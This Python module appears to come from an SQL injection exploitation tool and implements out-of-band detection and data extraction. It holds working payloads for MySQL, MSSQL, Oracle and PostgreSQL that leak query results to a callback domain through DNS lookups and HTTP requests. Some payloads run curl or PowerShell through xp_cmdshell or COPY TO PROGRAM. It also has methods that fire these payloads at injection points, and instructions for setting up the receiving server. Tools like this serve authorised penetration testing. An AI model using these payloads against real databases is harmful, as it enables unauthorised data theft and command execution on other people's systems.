"""Out-of-band SQL injection technique."""

from typing import Dict, List, Optional, Generator
import hashlib
import time
from .base import BaseTechnique, TechniqueResult
from ..core.injector import InjectionPoint


class OutOfBand(BaseTechnique):
    """Out-of-band SQL injection detection and exploitation."""

    name = "Out-of-band"
    risk_level = 2

    # OOB payloads using DNS exfiltration
    DNS_PAYLOADS = {
        'mysql': [
            # LOAD_FILE with UNC path (Windows)
            "' AND LOAD_FILE(CONCAT('\\\\\\\\',({query}),'.{domain}\\\\x'))-- -",
            # LOAD_FILE with alternative
            "' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\',({query}),'.{domain}\\\\x'))-- -",
        ],
        'mssql': [
            # xp_dirtree
            "'; EXEC master..xp_dirtree '\\\\'+({query})+'.{domain}\\x'-- -",
            # xp_fileexist
            "'; EXEC master..xp_fileexist '\\\\'+({query})+'.{domain}\\x'-- -",
            # xp_subdirs
            "'; EXEC master..xp_subdirs '\\\\'+({query})+'.{domain}\\x'-- -",
            # fn_xe_file_target_read_file
            "'; SELECT * FROM fn_xe_file_target_read_file('\\\\'+({query})+'.{domain}\\x',null,null,null)-- -",
        ],
        'oracle': [
            # UTL_HTTP
            "' AND UTL_HTTP.REQUEST('http://'+({query})+'.{domain}/')=''-- -",
            # UTL_INADDR
            "' AND UTL_INADDR.GET_HOST_ADDRESS(({query})||'.{domain}')=''-- -",
            # HTTPURITYPE
            "' AND HTTPURITYPE('http://'+({query})+'.{domain}/').GETCLOB()=''-- -",
            # DBMS_LDAP
            "' AND DBMS_LDAP.INIT((({query})||'.{domain}'),80)=''-- -",
        ],
        'postgresql': [
            # COPY TO
            "'; COPY (SELECT ({query})) TO PROGRAM 'nslookup '||({query})||'.{domain}'-- -",
            # dblink (requires extension)
            "'; SELECT dblink_send_query('host={domain} dbname=x','SELECT 1')-- -",
        ],
    }

    # HTTP-based OOB payloads
    HTTP_PAYLOADS = {
        'mysql': [
            # INTO OUTFILE (requires FILE privilege)
            "' UNION SELECT ({query}) INTO OUTFILE '/tmp/x' LINES TERMINATED BY 'http://{domain}/'-- -",
        ],
        'mssql': [
            # xp_cmdshell with curl/wget
            "'; EXEC xp_cmdshell 'curl http://{domain}/?d='+({query})-- -",
            "'; EXEC xp_cmdshell 'powershell IWR http://{domain}/?d='+({query})-- -",
        ],
        'oracle': [
            "' AND UTL_HTTP.REQUEST('http://{domain}/?d='||({query}))||''=''-- -",
        ],
        'postgresql': [
            "'; COPY (SELECT ({query})) TO PROGRAM 'curl http://{domain}/?d='||({query})-- -",
        ],
    }

    def __init__(self, *args, callback_domain: str = None, **kwargs):
        super().__init__(*args, **kwargs)
        self.callback_domain = callback_domain
        self.callback_id = None

    def set_callback_domain(self, domain: str):
        """Set the callback domain for OOB exfiltration."""
        self.callback_domain = domain

    def generate_callback_id(self) -> str:
        """Generate unique callback ID for tracking."""
        self.callback_id = hashlib.md5(
            f"{time.time()}{id(self)}".encode()
        ).hexdigest()[:8]
        return self.callback_id

    def get_payloads(self) -> Generator[str, None, None]:
        """Generate OOB payloads."""
        if not self.callback_domain:
            return

        callback_id = self.generate_callback_id()
        domain = f"{callback_id}.{self.callback_domain}"

        # DNS payloads
        for dbms, payloads in self.DNS_PAYLOADS.items():
            if self.target_dbms and self.target_dbms != dbms:
                continue
            for payload in payloads:
                yield payload.format(query="SELECT 1", domain=domain)

    def test(self, point: InjectionPoint) -> Optional[TechniqueResult]:
        """
        Test for OOB injection.

        NOTE: This requires an external callback server to verify.
        Returns a result indicating the payloads were sent, but
        vulnerability confirmation requires checking the callback server.
        """
        if not self.callback_domain:
            return None

        callback_id = self.generate_callback_id()
        domain = f"{callback_id}.{self.callback_domain}"

        successful_payloads = []

        for dbms, payloads in self.DNS_PAYLOADS.items():
            if self.target_dbms and self.target_dbms != dbms:
                continue

            for payload_template in payloads:
                payload = payload_template.format(query="SELECT 1", domain=domain)
                resp, _ = self.make_request(point, payload)

                if resp:
                    # We can't confirm OOB without callback server
                    # Just record that we sent the payload
                    successful_payloads.append({
                        'dbms': dbms,
                        'payload': payload,
                        'callback_id': callback_id,
                    })

        if successful_payloads:
            return TechniqueResult(
                vulnerable=False,  # Can't confirm without callback
                payload=successful_payloads[0]['payload'],
                confidence=0.0,  # Unknown until callback received
                dbms=None,
                details={
                    'callback_domain': self.callback_domain,
                    'callback_id': callback_id,
                    'payloads_sent': len(successful_payloads),
                    'message': 'Check callback server for DNS/HTTP requests',
                }
            )

        return None

    def extract_data_dns(self, point: InjectionPoint, query: str,
                         dbms: str = None) -> Optional[str]:
        """
        Extract data via DNS exfiltration.

        The extracted data will appear as a subdomain in DNS queries
        to the callback server.
        """
        if not self.callback_domain:
            return None

        dbms = dbms or self.target_dbms
        if not dbms:
            return None

        callback_id = self.generate_callback_id()
        domain = f"{callback_id}.{self.callback_domain}"

        payloads = self.DNS_PAYLOADS.get(dbms, [])

        for payload_template in payloads:
            payload = payload_template.format(query=query, domain=domain)
            resp, _ = self.make_request(point, payload)

            if resp:
                return f"Data sent to DNS callback: {callback_id}.{self.callback_domain}"

        return None

    def extract_data_http(self, point: InjectionPoint, query: str,
                          dbms: str = None) -> Optional[str]:
        """
        Extract data via HTTP callback.

        The extracted data will appear in the query string of HTTP requests
        to the callback server.
        """
        if not self.callback_domain:
            return None

        dbms = dbms or self.target_dbms
        if not dbms:
            return None

        payloads = self.HTTP_PAYLOADS.get(dbms, [])

        for payload_template in payloads:
            payload = payload_template.format(query=query, domain=self.callback_domain)
            resp, _ = self.make_request(point, payload)

            if resp:
                return f"Data sent to HTTP callback: {self.callback_domain}"

        return None

    @staticmethod
    def get_callback_server_info() -> str:
        """Return information about setting up a callback server."""
        return """
OOB (Out-of-Band) SQL injection requires a callback server to receive exfiltrated data.

Options for callback servers:
1. Burp Collaborator (Burp Suite Professional)
2. interactsh (https://github.com/projectdiscovery/interactsh)
3. dnslog.cn or similar free DNS logging services
4. Custom DNS server with logging

Setup steps:
1. Set up your callback server/domain
2. Configure DNS to point to your server
3. Pass the domain to --oob-domain option
4. Monitor for incoming DNS/HTTP requests
5. Data will appear as subdomains or query parameters
"""
